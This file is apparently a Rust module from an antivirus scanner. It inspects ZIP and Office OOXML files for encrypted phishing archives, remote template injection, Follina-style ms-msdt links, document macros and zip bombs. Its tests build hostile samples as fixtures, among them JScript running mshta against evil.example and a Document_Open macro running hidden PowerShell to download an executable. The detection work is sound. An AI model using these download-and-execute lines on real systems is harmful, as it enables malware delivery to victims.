//! 压缩包与 Office OOXML 文档内部检查：zip / docx / docm / xlsm 等
//!
//! - 逐个解出条目，按普通文件同样的规则检查（嵌套压缩包最多再进一层）
//! - 加密压缩包内只有少量文件且含可执行文件 / 脚本：钓鱼邮件典型手法
//! - OOXML 远程模板注入（attachedTemplate 指向网址）与 Follina（ms-msdt:）
//!
//! 只用 flate2 解压，不引入额外依赖；限制条目数、单条与总解压体积，防压缩炸弹

use std::io::Read;

use super::*;

/// 会被当作 zip 打开的扩展名
pub(super) const ARCHIVE_EXTS: &[&str] = &[
    "zip", "docx", "docm", "dotx", "dotm", "xlsx", "xlsm", "xltm", "xlam", "pptx", "pptm", "ppsm", "potm",
];
/// 进入检查的压缩包体积上限
pub(super) const ARCHIVE_MAX_BYTES: u64 = 48 * 1024 * 1024;
const MAX_ENTRIES: usize = 2000;
const MAX_INSPECT: usize = 400;
const ENTRY_MAX_BYTES: u64 = 24 * 1024 * 1024;
const TOTAL_MAX_BYTES: u64 = 96 * 1024 * 1024;

/// 加密压缩包里这些类型的文件属于高危
const RISKY_IN_ENCRYPTED: &[&str] = &[
    "exe", "scr", "com", "pif", "msi", "js", "jse", "vbs", "vbe", "wsf", "hta", "lnk", "bat", "cmd", "ps1", "iso", "img",
    "app", "pkg", "dmg", "command",
];

struct CdEntry {
    name: String,
    flags: u16,
    method: u16,
    comp: u64,
    size: u64,
    local: u64,
}

fn u16_at(d: &[u8], i: usize) -> Option<u16> {
    Some(u16::from_le_bytes(d.get(i..i + 2)?.try_into().ok()?))
}
fn u32_at(d: &[u8], i: usize) -> Option<u32> {
    Some(u32::from_le_bytes(d.get(i..i + 4)?.try_into().ok()?))
}

/// 解析中央目录
fn central_directory(d: &[u8]) -> Option<Vec<CdEntry>> {
    let tail_from = d.len().saturating_sub(22 + 65535);
    let eocd = memchr::memmem::rfind(&d[tail_from..], b"PK\x05\x06")? + tail_from;
    let count = u16_at(d, eocd + 10)? as usize;
    let mut p = u32_at(d, eocd + 16)? as usize;
    let mut out = Vec::with_capacity(count.min(MAX_ENTRIES));
    for _ in 0..count.min(MAX_ENTRIES) {
        if u32_at(d, p)? != 0x0201_4b50 {
            break;
        }
        let name_len = u16_at(d, p + 28)? as usize;
        let extra_len = u16_at(d, p + 30)? as usize;
        let comment_len = u16_at(d, p + 32)? as usize;
        let name = String::from_utf8_lossy(d.get(p + 46..p + 46 + name_len)?).into_owned();
        out.push(CdEntry {
            name,
            flags: u16_at(d, p + 8)?,
            method: u16_at(d, p + 10)?,
            comp: u32_at(d, p + 20)? as u64,
            size: u32_at(d, p + 24)? as u64,
            local: u32_at(d, p + 42)? as u64,
        });
        p += 46 + name_len + extra_len + comment_len;
    }
    Some(out)
}

/// 解出单个条目（只支持存储与 deflate；加密、超限返回 None）
fn extract(d: &[u8], e: &CdEntry) -> Option<Vec<u8>> {
    if e.flags & 1 != 0 || e.size > ENTRY_MAX_BYTES {
        return None;
    }
    let lp = e.local as usize;
    if u32_at(d, lp)? != 0x0403_4b50 {
        return None;
    }
    let start = lp + 30 + u16_at(d, lp + 26)? as usize + u16_at(d, lp + 28)? as usize;
    let raw = d.get(start..start.checked_add(e.comp as usize)?)?;
    match e.method {
        0 => Some(raw.to_vec()),
        8 => {
            let mut out = Vec::with_capacity(e.size.min(ENTRY_MAX_BYTES) as usize);
            // 按声明体积 + 1 截断：声明与实际不符的压缩炸弹也读不爆内存
            flate2::read::DeflateDecoder::new(raw).take(ENTRY_MAX_BYTES + 1).read_to_end(&mut out).ok()?;
            (out.len() as u64 <= ENTRY_MAX_BYTES).then_some(out)
        }
        _ => None,
    }
}

fn entry_ext(name: &str) -> String {
    lower_ext(Path::new(name))
}

/// 检查压缩包；命中时说明里带上条目名
pub(super) fn scan_archive(path: &Path, ext: &str, data: &[u8], db: &VirusDb, depth: u8) -> Option<Hit> {
    if !ARCHIVE_EXTS.contains(&ext) || !data.starts_with(b"PK\x03\x04") {
        return None;
    }
    let entries = central_directory(data)?;
    let ooxml = ext != "zip";

    // 加密钓鱼包：文件不多、名字可见、含可执行 / 脚本
    if !ooxml && entries.len() <= 6 {
        if let Some(e) = entries
            .iter()
            .find(|e| e.flags & 1 != 0 && RISKY_IN_ENCRYPTED.contains(&entry_ext(&e.name).as_str()))
        {
            return Some((
                (
                    "Heur.Archive.EncryptedExec".into(),
                    "加密压缩包投递".into(),
                    Severity::Medium,
                    format!("加密压缩包内含可执行文件「{}」，钓鱼邮件常用密码压缩包躲避查杀", e.name),
                ),
                Engine::Heuristic,
            ));
        }
    }

    let mut total = 0u64;
    let mut inspected = 0usize;
    for e in &entries {
        if inspected >= MAX_INSPECT || total >= TOTAL_MAX_BYTES {
            break;
        }
        if e.name.ends_with('/') {
            continue;
        }
        let iext = entry_ext(&e.name);
        let lower = e.name.to_ascii_lowercase();
        let rels = ooxml && (lower.ends_with(".rels") || lower.ends_with("document.xml.rels"));
        let vba = lower.ends_with("vbaproject.bin");
        let nested = ARCHIVE_EXTS.contains(&iext.as_str()) || office::MACRO_EXTS.contains(&iext.as_str());
        let virt = path.join(&e.name);
        // OOXML 里绝大部分是 xml / 图片，只看宏工程、关系文件与真正的可执行内容
        let wanted = rels || vba || nested || is_candidate(&virt, e.size.max(1)) && !(ooxml && DATA_EXTS.contains(&iext.as_str()));
        if !wanted {
            continue;
        }
        if nested && !vba && depth >= 1 {
            continue;
        }
        let Some(body) = extract(data, e) else { continue };
        inspected += 1;
        total += body.len() as u64;
        if rels {
            let t = String::from_utf8_lossy(&body).to_ascii_lowercase();
            if let Some(k) = office_remote().iter().find(|k| t.contains(k.as_str())) {
                let remote = t.contains("targetmode=\"external\"") && (t.contains("http://") || t.contains("https://") || t.contains("\\\\"));
                if k == "attachedtemplate" && !remote {
                    continue;
                }
                let (name, family, sev, detail) = if k == "attachedtemplate" {
                    ("Trojan.Office.RemoteTemplate", "远程模板注入", Severity::High, "文档打开时从远程地址加载模板，常用来绕过宏检查投递宏病毒")
                } else {
                    ("Exploit.Office.Follina", "Office 漏洞利用", Severity::Critical, "文档引用 ms-msdt / search-ms 协议，打开即可远程执行代码（Follina 类漏洞）")
                };
                return Some(((name.into(), family.into(), sev, detail.into()), Engine::Heuristic));
            }
            continue;
        }
        // 嵌套压缩包只再展开一层
        if nested && depth >= 1 {
            continue;
        }
        let sha = sha256_hex(&body);
        if let Some(((n, f, s, d), eng)) = analyze(&virt, &iext, &body, &sha, db, depth + 1) {
            // 文档自带的宏工程直接说明是文档宏；压缩包里的文件标出条目名
            let d = if vba { d } else { format!("压缩包内「{}」：{d}", e.name) };
            return Some(((n, f, s, d), eng));
        }
    }
    None
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use std::io::Write;

    /// 测试用：生成 zip（deflate），`encrypted` 只设置加密标志位
    pub(crate) fn make_zip(files: &[(&str, &[u8])], encrypted: bool) -> Vec<u8> {
        let mut out = Vec::new();
        let mut cd = Vec::new();
        for (name, body) in files {
            let mut enc = flate2::write::DeflateEncoder::new(Vec::new(), flate2::Compression::default());
            enc.write_all(body).unwrap();
            let comp = enc.finish().unwrap();
            let off = out.len() as u32;
            let flags: u16 = if encrypted { 1 } else { 0 };
            out.extend_from_slice(b"PK\x03\x04");
            out.extend_from_slice(&20u16.to_le_bytes());
            out.extend_from_slice(&flags.to_le_bytes());
            out.extend_from_slice(&8u16.to_le_bytes());
            out.extend_from_slice(&[0; 8]);
            out.extend_from_slice(&(comp.len() as u32).to_le_bytes());
            out.extend_from_slice(&(body.len() as u32).to_le_bytes());
            out.extend_from_slice(&(name.len() as u16).to_le_bytes());
            out.extend_from_slice(&0u16.to_le_bytes());
            out.extend_from_slice(name.as_bytes());
            out.extend_from_slice(&comp);
            cd.extend_from_slice(b"PK\x01\x02");
            cd.extend_from_slice(&20u16.to_le_bytes());
            cd.extend_from_slice(&20u16.to_le_bytes());
            cd.extend_from_slice(&flags.to_le_bytes());
            cd.extend_from_slice(&8u16.to_le_bytes());
            cd.extend_from_slice(&[0; 8]);
            cd.extend_from_slice(&(comp.len() as u32).to_le_bytes());
            cd.extend_from_slice(&(body.len() as u32).to_le_bytes());
            cd.extend_from_slice(&(name.len() as u16).to_le_bytes());
            cd.extend_from_slice(&[0; 12]);
            cd.extend_from_slice(&off.to_le_bytes());
            cd.extend_from_slice(name.as_bytes());
        }
        let cd_off = out.len() as u32;
        out.extend_from_slice(&cd);
        out.extend_from_slice(b"PK\x05\x06");
        out.extend_from_slice(&[0; 4]);
        out.extend_from_slice(&(files.len() as u16).to_le_bytes());
        out.extend_from_slice(&(files.len() as u16).to_le_bytes());
        out.extend_from_slice(&(cd.len() as u32).to_le_bytes());
        out.extend_from_slice(&cd_off.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes());
        out
    }

    fn run(name: &str, data: &[u8]) -> Option<Hit> {
        let ext = lower_ext(Path::new(name));
        analyze(Path::new(name), &ext, data, &sha256_hex(data), &Default::default(), 0)
    }

    #[test]
    fn eicar_inside_zip_and_nested_zip() {
        let z = make_zip(&[("readme.txt", b"hi"), ("tools/eicar.com", eicar())], false);
        let hit = run("下载.zip", &z).expect("应检出压缩包内 EICAR");
        assert_eq!(hit.0 .0, "EICAR-Test-File");
        assert!(hit.0 .3.contains("tools/eicar.com"));
        let outer = make_zip(&[("inner.zip", &z)], false);
        assert!(run("outer.zip", &outer).is_some(), "嵌套一层也要检出");
        let outer2 = make_zip(&[("l2.zip", &outer)], false);
        assert!(run("outer2.zip", &outer2).is_none(), "超过嵌套层数不再展开");
    }

    #[test]
    fn script_inside_zip() {
        let z = make_zip(&[("invoice.js", b"var s=new ActiveXObject('WScript.Shell');s.Run('mshta http://evil.example/a.hta');")], false);
        let hit = run("invoice.zip", &z).expect("应检出");
        assert_eq!(hit.0 .0, "Trojan.Downloader.LOLBin");
    }

    #[test]
    fn encrypted_phishing_archive() {
        let z = make_zip(&[("发票.exe", b"MZ....")], true);
        assert_eq!(run("发票.zip", &z).unwrap().0 .0, "Heur.Archive.EncryptedExec");
        // 加密但只有文档 / 文件很多：不报
        assert!(run("资料.zip", &make_zip(&[("a.pdf", b"%PDF")], true)).is_none());
    }

    #[test]
    fn clean_zip_and_docx() {
        let z = make_zip(&[("a.txt", b"hello"), ("b.png", b"\x89PNG....IEND....")], false);
        assert!(run("ok.zip", &z).is_none());
        let rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/></Relationships>"#;
        let d = make_zip(&[("word/_rels/document.xml.rels", rels), ("word/document.xml", b"<w:document/>")], false);
        assert!(run("报告.docx", &d).is_none());
    }

    #[test]
    fn remote_template_and_follina() {
        let rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://evil.example/t.dotm" TargetMode="External"/></Relationships>"#;
        let d = make_zip(&[("word/_rels/settings.xml.rels", rels)], false);
        assert_eq!(run("合同.docx", &d).unwrap().0 .0, "Trojan.Office.RemoteTemplate");
        // 本地模板不报
        let local = br#"<Relationships><Relationship Type=".../attachedTemplate" Target="file:///C:/Normal.dotm"/></Relationships>"#;
        assert!(run("合同.docx", &make_zip(&[("word/_rels/settings.xml.rels", local)], false)).is_none());
        let f = br#"<Relationship Type=".../oleObject" Target="mhtml:https://x/!x-usc:ms-msdt:/id PCWDiagnostic" TargetMode="External"/>"#;
        assert_eq!(run("a.docx", &make_zip(&[("word/_rels/document.xml.rels", f)], false)).unwrap().0 .0, "Exploit.Office.Follina");
    }

    #[test]
    fn macro_in_docm() {
        let src = b"Attribute VB_Name = \"ThisDocument\"\r\nPrivate Sub Document_Open()\r\nCreateObject(\"WScript.Shell\").Run \"powershell -w hidden -c iwr http://x/a.exe\"\r\nEnd Sub\r\n";
        let bin = [vec![0u8; 512], office::tests::pack_literal(src)].concat();
        let d = make_zip(&[("word/vbaProject.bin", &bin)], false);
        let hit = run("通知.docm", &d).expect("应检出文档宏");
        assert_eq!(hit.0 .0, "Trojan.Macro.Exec");
        assert!(!hit.0 .3.contains("压缩包内"));
    }

    #[test]
    fn zip_bomb_entry_is_skipped() {
        let big = vec![0u8; (ENTRY_MAX_BYTES + 10) as usize];
        let z = make_zip(&[("bomb.exe", &big)], false);
        assert!(run("bomb.zip", &z).is_none());
    }
}
